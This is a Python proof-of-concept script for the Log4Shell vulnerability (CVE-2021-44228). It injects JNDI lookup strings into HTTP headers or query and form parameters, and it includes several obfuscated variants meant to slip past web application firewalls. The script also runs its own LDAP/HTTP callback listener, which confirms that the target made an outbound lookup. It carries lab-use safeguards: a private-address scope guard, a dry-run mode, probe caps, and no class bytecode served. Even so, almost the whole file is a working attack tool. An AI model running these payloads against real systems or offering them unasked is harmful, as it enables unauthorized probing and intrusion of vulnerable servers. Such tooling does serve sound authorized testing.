#!/usr/bin/env python3
"""log4shell (CVE-2021-44228) JNDI injection PoC with local callback listener (t05).

Injects a ``${jndi:ldap://<callback>/<token>}`` lookup into a header or a
query/form parameter and listens on the callback port for the resulting
JNDI/LDAP (or plain HTTP/raw TCP) connection.  The listener answers the LDAP
bind/search with an empty success result: enough to prove the lookup happened,
without ever serving bytecode.

Authorized lab use only (isolated VM / CTF / engagement scope).

Usage:
    # see exactly what would be sent, send nothing
    python3 log4shell.py --url http://10.0.0.5/ --vector header --dry-run

    # header injection, local listener on 9090
    python3 log4shell.py --url http://10.0.0.5/ --vector header \
        --header-name User-Agent --callback-host 192.168.56.1

    # query parameter injection
    python3 log4shell.py --url http://10.0.0.5/search --vector param \
        --param q --callback-host 192.168.56.1

    # listener only, for manual / other tooling
    python3 log4shell.py --listen-only --bind 0.0.0.0

Safety model:
  * scope guard: private/loopback targets only unless --allow-public
  * preflight read-only GET of the target neither carries nor triggers the payload
  * one probe per run by default, --min-interval throttling, --stop-after cap
  * --dry-run renders the request without opening a socket
  * SIGINT/SIGTERM stop cleanly; partial results are kept
"""

import argparse
import datetime as _dt
import http.client
import ipaddress
import json
import random
import re
import signal
import socket
import ssl
import sys
import threading
import time
import urllib.parse

VERSION = "t05-log4shell/1.0"
DEFAULT_CALLBACK_PORT = 9090
DEFAULT_HEADERS = ["User-Agent", "X-Api-Version"]

EXIT_OK = 0
EXIT_USAGE = 2
EXIT_NO_CALLBACK = 3
EXIT_PREFLIGHT = 4
EXIT_SCOPE = 5
EXIT_LISTEN = 6
EXIT_INTERRUPTED = 130

_STOP = False

_ASCII_RUN = re.compile(rb"[ -~]{3,}")
_SAFE_HOST = re.compile(r"[A-Za-z0-9._:-]+")


# --------------------------------------------------------------------------- #
# helpers
# --------------------------------------------------------------------------- #

def log(msg=""):
    print(msg, flush=True)


def _sig(signum, frame):
    global _STOP
    _STOP = True


def _host_is_local(host):
    try:
        infos = socket.getaddrinfo(host, None, proto=socket.IPPROTO_TCP)
    except OSError:
        return None
    for info in infos:
        ip = ipaddress.ip_address(info[4][0])
        if ip.is_loopback or ip.is_private or ip.is_link_local:
            return True
    return False


def _is_loopback_host(host):
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_loopback
    except ValueError:
        try:
            infos = socket.getaddrinfo(host, None, proto=socket.IPPROTO_TCP)
        except OSError:
            return False
        return any(ipaddress.ip_address(i[4][0]).is_loopback for i in infos)


def build_payload(args, token):
    """Render the JNDI lookup string, optionally obfuscated for WAF demos."""
    if args.payload:
        return args.payload
    host = args.callback_host
    if not _SAFE_HOST.fullmatch(host):
        raise SystemExit("callback host contains characters that would break the payload: %r" % host)
    url = "%s://%s:%d/%s" % (args.scheme, host, args.callback_port, token)
    obf = args.obfuscate
    if obf == "none":
        body = "jndi:" + url
    elif obf == "lower":
        body = "${lower:j}${lower:n}${lower:d}${lower:i}:" + url
    elif obf == "env":
        body = "${env:T05_UNSET:-j}ndi:" + url
    elif obf == "mixed":
        body = "${lower:j}${::-n}d${lower:i}:" + url
    else:  # validated by argparse
        raise SystemExit("unknown obfuscation mode")
    return "${" + body + "}"


def prepare_request(args, payload):
    """Build the HTTP request pieces (method, path, headers, body)."""
    parts = urllib.parse.urlsplit(args.url)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("--url must be an absolute http(s) URL")
    host = parts.hostname
    port = parts.port or (443 if parts.scheme == "https" else 80)
    path = parts.path or "/"
    headers = []
    body = None

    existing = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
    qs_items = ["%s=%s" % (urllib.parse.quote(k, safe=""),
                          urllib.parse.quote(v, safe="")) for k, v in existing]

    if args.vector == "header":
        for name in args.header_names:
            headers.append((name, args.prefix + payload + args.suffix))
    else:
        if args.method == "GET":
            val = urllib.parse.quote(payload, safe="") if args.urlencode else payload
            qs_items.append("%s=%s" % (urllib.parse.quote(args.param, safe=""), val))
            if qs_items:
                path += "?" + "&".join(qs_items)
        else:
            val = urllib.parse.quote(payload, safe="") if args.urlencode else payload
            body = "%s=%s" % (urllib.parse.quote(args.param, safe=""), val)
            headers.append(("Content-Type", "application/x-www-form-urlencoded"))
            if qs_items:
                path += "?" + "&".join(qs_items)

    if parts.username is not None:
        import base64
        creds = "%s:%s" % (urllib.parse.unquote(parts.username),
                           urllib.parse.unquote(parts.password or ""))
        headers.append(("Authorization", "Basic " + base64.b64encode(creds.encode()).decode()))

    return {
        "scheme": parts.scheme,
        "host": host,
        "port": port,
        "method": args.method,
        "path": path,
        "headers": headers,
        "body": body,
    }


def render_request(req):
    lines = ["%s %s HTTP/1.1" % (req["method"], req["path"]),
             "Host: %s:%d" % (req["host"], req["port"])]
    for k, v in req["headers"]:
        lines.append("%s: %s" % (k, v))
    if req["body"] is not None:
        lines.append("Content-Length: %d" % len(req["body"]))
    lines.append("Connection: close")
    text = "\n".join(lines) + "\n\n"
    if req["body"] is not None:
        text += req["body"] + "\n"
    return text


def send_request(req, timeout, insecure):
    if req["scheme"] == "https":
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        conn = http.client.HTTPSConnection(req["host"], req["port"],
                                           timeout=timeout, context=ctx)
    else:
        conn = http.client.HTTPConnection(req["host"], req["port"], timeout=timeout)
    conn.putrequest(req["method"], req["path"])
    for k, v in req["headers"]:
        conn.putheader(k, v)
    body = None
    if req["body"] is not None:
        body = req["body"].encode("utf-8")
        conn.putheader("Content-Length", str(len(body)))
    conn.putheader("Connection", "close")
    conn.endheaders(body)
    resp = conn.getresponse()
    resp.read(2048)
    status = resp.status
    conn.close()
    return status


def preflight(url, timeout, insecure):
    parts = urllib.parse.urlsplit(url)
    host = parts.hostname
    port = parts.port or (443 if parts.scheme == "https" else 80)
    path = parts.path or "/"
    if parts.query:
        path += "?" + parts.query
    if parts.scheme == "https":
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=ctx)
    else:
        conn = http.client.HTTPConnection(host, port, timeout=timeout)
    conn.putrequest("GET", path)
    conn.putheader("User-Agent", "t05-preflight/1.0")
    conn.putheader("Connection", "close")
    conn.endheaders()
    resp = conn.getresponse()
    resp.read(1024)
    status = resp.status
    server = resp.getheader("Server") or "-"
    conn.close()
    return status, server


# --------------------------------------------------------------------------- #
# minimal BER / LDAP
# --------------------------------------------------------------------------- #

def _ber_len(buf, i):
    if i >= len(buf):
        raise ValueError("truncated length")
    l = buf[i]
    i += 1
    if l & 0x80:
        n = l & 0x7F
        if n == 0 or n > 4 or i + n > len(buf):
            raise ValueError("bad long-form length")
        l = int.from_bytes(buf[i:i + n], "big")
        i += n
    return l, i


def _ber_tlv(buf, i=0):
    if i >= len(buf):
        raise ValueError("truncated tag")
    tag = buf[i]
    i += 1
    l, i = _ber_len(buf, i)
    if i + l > len(buf):
        raise ValueError("truncated content")
    return tag, buf[i:i + l], i + l


def _enc_len(n):
    if n < 0x80:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def _enc_tlv(tag, content):
    return bytes([tag]) + _enc_len(len(content)) + content


def _enc_int(value):
    if value <= 0:
        return b"\x02\x01\x00"
    b = value.to_bytes((value.bit_length() + 7) // 8, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return b"\x02" + _enc_len(len(b)) + b


def _ldap_result_op(op_tag, msgid):
    body = b"\x0a\x01\x00" + b"\x04\x00" + b"\x04\x00"  # success, "", ""
    return _enc_tlv(0x30, _enc_int(msgid) + _enc_tlv(op_tag, body))


def _pdu_total(buf):
    """Total byte length of the first BER TLV in buf, or None if incomplete."""
    if len(buf) < 2:
        return None
    l = buf[1]
    if l & 0x80:
        n = l & 0x7F
        if n == 0 or n > 4:
            return None
        if len(buf) < 2 + n:
            return None
        total = int.from_bytes(buf[2:2 + n], "big") + 2 + n
    else:
        total = l + 2
    if len(buf) < total:
        return None
    return total


def parse_ldap(data):
    tag, content, _ = _ber_tlv(data, 0)
    if tag != 0x30:
        raise ValueError("not an LDAPMessage")
    _, mid_b, pos = _ber_tlv(content, 0)
    msgid = int.from_bytes(mid_b, "big")
    op_tag, op, _ = _ber_tlv(content, pos)
    return msgid, op_tag, op


def _ascii_runs(buf, limit=4):
    out = []
    for m in _ASCII_RUN.finditer(buf):
        s = m.group().decode("ascii", "replace")
        if s not in out:
            out.append(s)
        if len(out) >= limit:
            break
    return out


# --------------------------------------------------------------------------- #
# callback listener
# --------------------------------------------------------------------------- #

_HTTP_METHODS = (b"GET ", b"POST ", b"HEAD ", b"PUT ", b"OPTIONS ",
                 b"DELETE ", b"PATCH ", b"PRI ", b"CONNECT ")


def _looks_http(data):
    if not data:
        return False
    first = data.split(b"\r\n", 1)[0]
    if len(first) > 8192:
        return False
    return any(first.startswith(m) for m in _HTTP_METHODS)


class CallbackListener:
    """Dual-protocol (HTTP + LDAP) callback detector on one TCP port."""

    def __init__(self, bind, port, needle, jsonl_path=None, on_event=None):
        self.bind = bind
        self.requested_port = port
        self.needle = needle
        self.needle_bytes = needle.encode() if needle else b""
        self.jsonl_path = jsonl_path
        self.on_event = on_event
        self.sock = None
        self.port = None
        self.events = []
        self._lock = threading.Lock()
        self._stop = threading.Event()
        self._thread = None

    # -- lifecycle --------------------------------------------------------- #

    def start(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((self.bind, self.requested_port))
        sock.listen(64)
        sock.settimeout(0.5)
        self.sock = sock
        self.port = sock.getsockname()[1]
        self._thread = threading.Thread(target=self._accept_loop, daemon=True)
        self._thread.start()
        return self.port

    def close(self):
        self._stop.set()
        if self.sock is not None:
            try:
                self.sock.close()
            except OSError:
                pass
        if self._thread is not None:
            self._thread.join(timeout=1.0)
        self.sock = None

    def _accept_loop(self):
        while not self._stop.is_set():
            try:
                conn, addr = self.sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            threading.Thread(target=self._handle, args=(conn, addr), daemon=True).start()

    # -- per-connection ---------------------------------------------------- #

    def _handle(self, conn, addr):
        conn.settimeout(3.0)
        buf = b""
        first = True
        try:
            while not self._stop.is_set():
                try:
                    chunk = conn.recv(8192)
                except socket.timeout:
                    break
                except OSError:
                    break
                if not chunk:
                    break
                buf += chunk
                if first:
                    first = False
                    if _looks_http(buf):
                        self._read_http_headers(conn, buf)
                        self._handle_http(conn, addr, buf)
                        return
                    if buf[:1] != b"\x30":
                        self._record_tcp(addr, buf)
                        return
                if buf[:1] != b"\x30":
                    break
                while True:
                    total = _pdu_total(buf)
                    if total is None:
                        break
                    pdu, buf = buf[:total], buf[total:]
                    self._handle_ldap(conn, addr, pdu)
                    if not buf:
                        break
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def _read_http_headers(self, conn, buf):
        deadline = time.time() + 3.0
        while b"\r\n\r\n" not in buf and time.time() < deadline and len(buf) < 65536:
            try:
                more = conn.recv(8192)
            except (socket.timeout, OSError):
                break
            if not more:
                break
            buf += more

    # -- protocol handlers ------------------------------------------------- #

    def _handle_http(self, conn, addr, data):
        head, _, body = data.partition(b"\r\n\r\n")
        lines = head.split(b"\r\n")
        reqline = lines[0].decode("latin-1", "replace")
        headers = {}
        for line in lines[1:]:
            if b":" in line:
                k, v = line.split(b":", 1)
                key = k.strip().decode("latin-1", "replace").lower()
                headers[key] = v.strip().decode("latin-1", "replace")
        bits = reqline.split(" ")
        method = bits[0] if bits else "-"
        path = bits[1] if len(bits) > 1 else "-"
        matched = self._matches(data)
        class_fetch = ".class" in path.lower() or any(
            ".class" in v.lower() for v in headers.values())
        summary = "HTTP %s %s" % (method, path[:120])
        if headers.get("user-agent"):
            summary += " ua=%r" % headers["user-agent"][:100]
        if class_fetch:
            summary += " [REMOTE CLASS FETCH ATTEMPT]"
        ev = {
            "proto": "http",
            "remote": "%s:%s" % addr[:2],
            "summary": summary,
            "matched": matched,
            "method": method,
            "path": path,
            "headers": headers,
            "class_fetch": class_fetch,
        }
        self._record(ev)
        try:
            conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n"
                         b"Content-Length: 3\r\nConnection: close\r\n\r\nok\n")
        except OSError:
            pass

    def _handle_ldap(self, conn, addr, pdu):
        try:
            msgid, op_tag, op = parse_ldap(pdu)
            labels = {0x60: "bind", 0x63: "search", 0x42: "unbind",
                      0x77: "extended", 0x6a: "modify"}
            label = labels.get(op_tag, "op-0x%02x" % op_tag)
            base = None
            if op_tag == 0x63:
                try:
                    _, base_b, _ = _ber_tlv(op, 0)
                    base = base_b.decode("utf-8", "replace")
                except ValueError:
                    pass
            strings = _ascii_runs(op)
            summary = "LDAP %s msgid=%d" % (label, msgid)
            if base:
                summary += " base=%r" % base[:120]
            elif strings:
                summary += " strings=%r" % strings[:3]
            matched = self._matches(pdu)
            ev = {
                "proto": "ldap",
                "remote": "%s:%s" % addr[:2],
                "summary": summary,
                "matched": matched,
                "msgid": msgid,
                "op": label,
                "base": base,
                "strings": strings,
            }
            self._record(ev)
            if op_tag == 0x60:
                reply = _ldap_result_op(0x61, msgid)   # BindResponse success
            elif op_tag == 0x63:
                reply = _ldap_result_op(0x65, msgid)   # SearchResultDone, 0 entries
            else:
                reply = None
            if reply:
                conn.sendall(reply)
        except (ValueError, IndexError) as exc:
            self._record_tcp(addr, pdu, note="malformed LDAP (%s)" % exc)

    def _record_tcp(self, addr, data, note=""):
        preview = data[:48].hex()
        ev = {
            "proto": "tcp",
            "remote": "%s:%s" % addr[:2],
            "summary": "TCP raw probe %s hex=%s" % (note, preview),
            "matched": self._matches(data),
            "raw_hex": preview,
            "raw_len": len(data),
        }
        self._record(ev)

    def _matches(self, data):
        return bool(self.needle_bytes) and self.needle_bytes in data

    # -- event sink -------------------------------------------------------- #

    def _record(self, ev):
        ev["ts"] = _dt.datetime.now().isoformat(timespec="seconds")
        ev.setdefault("matched", False)
        with self._lock:
            self.events.append(ev)
            ev["n"] = len(self.events)
        line = "[cb #%d] %s %-4s from %-21s %s" % (
            ev["n"], ev["ts"], ev["proto"].upper(), ev["remote"], ev["summary"])
        log(line)
        if ev["matched"]:
            log("         ^ token match: %s" % self.needle)
        if self.jsonl_path:
            try:
                with open(self.jsonl_path, "a", encoding="utf-8") as fh:
                    fh.write(json.dumps(ev, ensure_ascii=False) + "\n")
            except OSError as exc:
                log("[!] could not write callback log: %s" % exc)
        if self.on_event:
            self.on_event(ev)

    def counts(self):
        result = {}
        with self._lock:
            for ev in self.events:
                result[ev["proto"]] = result.get(ev["proto"], 0) + 1
        return result


# --------------------------------------------------------------------------- #
# main
# --------------------------------------------------------------------------- #

def parse_args(argv):
    p = argparse.ArgumentParser(
        description="log4shell (CVE-2021-44228) JNDI injection PoC + callback listener",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "examples:\n"
            "  %(prog)s --url http://10.0.0.5/ --vector header --dry-run\n"
            "  %(prog)s --url http://10.0.0.5/search --vector param --param q\n"
            "  %(prog)s --listen-only --bind 0.0.0.0\n"))
    p.add_argument("--url", "-u", help="target http(s) URL")
    p.add_argument("--vector", choices=["header", "param"], default="header",
                   help="where to inject the lookup (default: header)")
    p.add_argument("--header-name", action="append", dest="header_names",
                   metavar="NAME",
                   help="header to inject into (repeatable; default: %s)"
                        % ", ".join(DEFAULT_HEADERS))
    p.add_argument("--param", default="q", help="parameter name (default: q)")
    p.add_argument("--method", choices=["GET", "POST"], default="GET")
    p.add_argument("--scheme", choices=["ldap", "rmi", "dns", "http"],
                   default="ldap", help="JNDI scheme in the payload (default: ldap)")
    p.add_argument("--callback-host", default="127.0.0.1",
                   help="host the target should call back to (default: 127.0.0.1)")
    p.add_argument("--callback-port", type=int, default=DEFAULT_CALLBACK_PORT,
                   help="callback listener port (default: %d)" % DEFAULT_CALLBACK_PORT)
    p.add_argument("--obfuscate", choices=["none", "lower", "env", "mixed"],
                   default="none", help="obfuscate the 'jndi' token for WAF demos")
    p.add_argument("--payload", help="use this literal string instead of building one")
    p.add_argument("--prefix", default="", help="text before the payload in header mode")
    p.add_argument("--suffix", default="", help="text after the payload in header mode")
    p.add_argument("--no-urlencode", dest="urlencode", action="store_false",
                   help="leave ${...} unencoded in params")
    p.add_argument("--repeat", type=int, default=1, help="probe requests to send (default: 1)")
    p.add_argument("--stop-after", type=int, default=10,
                   help="hard cap on probe requests (default: 10)")
    p.add_argument("--min-interval", type=float, default=1.0,
                   help="seconds between probes (default: 1.0)")
    p.add_argument("--timeout", type=float, default=8.0, help="HTTP timeout seconds")
    p.add_argument("--insecure", action="store_true", help="skip TLS verification")
    p.add_argument("--dry-run", action="store_true",
                   help="print the request(s) without sending or listening")
    p.add_argument("--listen", dest="do_listen", action="store_true", default=True,
                   help="start the callback listener (default)")
    p.add_argument("--no-listen", dest="do_listen", action="store_false",
                   help="do not start the callback listener")
    p.add_argument("--listen-only", action="store_true",
                   help="run only the callback listener")
    p.add_argument("--bind", default=None,
                   help="listener bind address (default: 127.0.0.1, or 0.0.0.0 "
                        "when --callback-host is non-loopback)")
    p.add_argument("--listen-timeout", type=float, default=None,
                   help="seconds to wait for callbacks after probing "
                        "(default: 20; 0 with --listen-only = until Ctrl-C)")
    p.add_argument("--save-callbacks", metavar="PATH",
                   help="append callback events to this JSONL file")
    p.add_argument("--no-preflight", action="store_true",
                   help="skip the read-only reachability check")
    p.add_argument("--force", action="store_true",
                   help="continue even if preflight fails")
    p.add_argument("--allow-public", action="store_true",
                   help="allow targets outside loopback/private ranges")
    p.add_argument("--version", action="version", version=VERSION)
    args = p.parse_args(argv)

    if not args.header_names:
        args.header_names = list(DEFAULT_HEADERS)
    if args.repeat < 1:
        p.error("--repeat must be >= 1")
    if args.stop_after < 1:
        p.error("--stop-after must be >= 1")
    if args.repeat > args.stop_after:
        p.error("--repeat exceeds --stop-after budget (hard cap)")
    if not (0 < args.callback_port < 65536):
        p.error("--callback-port out of range")
    if not args.listen_only and not args.url:
        p.error("--url is required unless --listen-only is used")
    return args


def run_listen_only(args):
    bind = args.bind or "127.0.0.1"
    listener = CallbackListener(bind, args.callback_port, needle="", jsonl_path=args.save_callbacks)
    try:
        port = listener.start()
    except OSError as exc:
        log("[!] cannot bind %s:%d: %s" % (bind, args.callback_port, exc))
        return EXIT_LISTEN
    log("[*] %s" % VERSION)
    log("[*] callback listener on %s:%d (HTTP + LDAP/JNDI detector)" % (bind, port))
    log("[*] waiting for callbacks; Ctrl-C to stop%s" % (
        "" if not args.listen_timeout else " (timeout %.1fs)" % args.listen_timeout))
    deadline = time.time() + args.listen_timeout if args.listen_timeout else None
    try:
        while not _STOP and (deadline is None or time.time() < deadline):
            time.sleep(0.2)
    finally:
        listener.close()
    counts = listener.counts()
    log("[*] total callbacks: %d %s" % (len(listener.events), _fmt_counts(counts)))
    return EXIT_OK if listener.events else EXIT_NO_CALLBACK


def _fmt_counts(counts):
    order = ("http", "ldap", "tcp")
    shown = ["%s=%d" % (k, counts[k]) for k in order if k in counts]
    return "(" + ", ".join(shown) + ")" if shown else ""


def run_probe(args):
    token = "t05-" + "".join(random.choice("abcdef0123456789") for _ in range(10))
    try:
        payload = build_payload(args, token)
    except SystemExit as exc:
        log("[!] %s" % exc)
        return EXIT_USAGE

    req = prepare_request(args, payload)
    bind = args.bind
    if bind is None:
        bind = "127.0.0.1" if _is_loopback_host(args.callback_host) else "0.0.0.0"

    listen_timeout = args.listen_timeout
    if listen_timeout is None:
        listen_timeout = 20.0

    if args.dry_run:
        local = _host_is_local(urllib.parse.urlsplit(args.url).hostname or "")
        log("=== dry-run: nothing will be sent, no socket will be opened ===")
        log("[scope] target host local=%s (public targets need --allow-public)" % local)
        log("[*] virtual token : %s" % token)
        log("[*] payload       : %s" % payload)
        if args.do_listen:
            log("[*] listener      : would bind %s:%d (HTTP + LDAP/JNDI detector)"
                % (bind, args.callback_port))
        else:
            log("[*] listener      : disabled (--no-listen)")
        log("[*] probes        : %d request(s), one per %.1fs" % (args.repeat, args.min_interval))
        log("--- request ---")
        log(render_request(req).rstrip("\n"))
        return EXIT_OK

    # scope guard ---------------------------------------------------------- #
    target_host = urllib.parse.urlsplit(args.url).hostname
    local = _host_is_local(target_host)
    if local is None:
        log("[!] cannot resolve target host %r; refusing without --allow-public" % target_host)
        if not args.allow_public:
            return EXIT_SCOPE
    elif local is False and not args.allow_public:
        log("[!] target %r is not loopback/private; pass --allow-public for an authorized "
            "external target" % target_host)
        return EXIT_SCOPE

    log("[*] %s" % VERSION)
    log("[*] target  : %s" % args.url)
    log("[*] payload : %s" % payload)

    # preflight ------------------------------------------------------------ #
    if not args.no_preflight:
        try:
            status, server = preflight(args.url, args.timeout, args.insecure)
            log("[*] preflight: GET %s -> %s (server: %s)" % (args.url, status, server))
        except Exception as exc:  # noqa: BLE001 - report and decide
            log("[!] preflight failed: %s: %s" % (type(exc).__name__, exc))
            if not args.force:
                log("[!] aborting (use --force or --no-preflight to override)")
                return EXIT_PREFLIGHT
            log("[!] continuing because --force was given")
    else:
        log("[*] preflight: skipped (--no-preflight)")

    # listener ------------------------------------------------------------- #
    listener = None
    if args.do_listen:
        listener = CallbackListener(bind, args.callback_port, needle=token,
                                    jsonl_path=args.save_callbacks)
        try:
            port = listener.start()
        except OSError as exc:
            log("[!] cannot bind %s:%d: %s" % (bind, args.callback_port, exc))
            return EXIT_LISTEN
        log("[*] listener: %s:%d (HTTP + LDAP/JNDI detector)" % (bind, port))
        if bind == "0.0.0.0":
            log("[!] listener bound to 0.0.0.0 - reachable from the lab network; keep the run short")
    else:
        log("[*] listener: disabled (--no-listen)")

    # send ----------------------------------------------------------------- #
    sends = min(args.repeat, args.stop_after)
    statuses = []
    try:
        for i in range(sends):
            if _STOP:
                log("[!] interrupted before probe %d" % (i + 1))
                break
            if i:
                time.sleep(args.min_interval)
            try:
                status = send_request(req, args.timeout, args.insecure)
                statuses.append(status)
                log("[*] probe %d/%d -> HTTP %s" % (i + 1, sends, status))
            except Exception as exc:  # noqa: BLE001
                log("[!] probe %d/%d failed: %s: %s" % (i + 1, sends, type(exc).__name__, exc))
                break
    finally:
        pass

    # wait ---------------------------------------------------------------- #
    if listener is not None and not _STOP:
        log("[*] waiting up to %.1fs for callbacks on %s:%d ..."
            % (listen_timeout, bind, listener.port))
        deadline = time.time() + listen_timeout
        first_event_at = None
        while not _STOP and time.time() < deadline:
            if first_event_at is None and listener.events:
                first_event_at = time.time()
            # after the first callback, allow a short settle window for follow-ups
            if first_event_at is not None and time.time() > first_event_at + 3.0:
                break
            time.sleep(0.2)

    if listener is not None:
        listener.close()
        counts = listener.counts()
        n_events = len(listener.events)
        log("[*] sent %d probe(s) %s" % (sends, statuses))
        log("[*] callbacks: %d %s" % (n_events, _fmt_counts(counts)))
        if n_events:
            log("[*] verdict: VULNERABLE - JNDI lookup reached the callback listener")
            return EXIT_OK
        log("[!] verdict: no callback within %.1fs" % listen_timeout)
        return EXIT_NO_CALLBACK

    log("[*] sent %d probe(s) %s; listener disabled, result unknown" % (sends, statuses))
    return EXIT_OK


def main(argv=None):
    signal.signal(signal.SIGINT, _sig)
    signal.signal(signal.SIGTERM, _sig)
    args = parse_args(sys.argv[1:] if argv is None else argv)
    random.seed()
    if args.listen_only:
        return run_listen_only(args)
    return run_probe(args)


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(EXIT_INTERRUPTED)
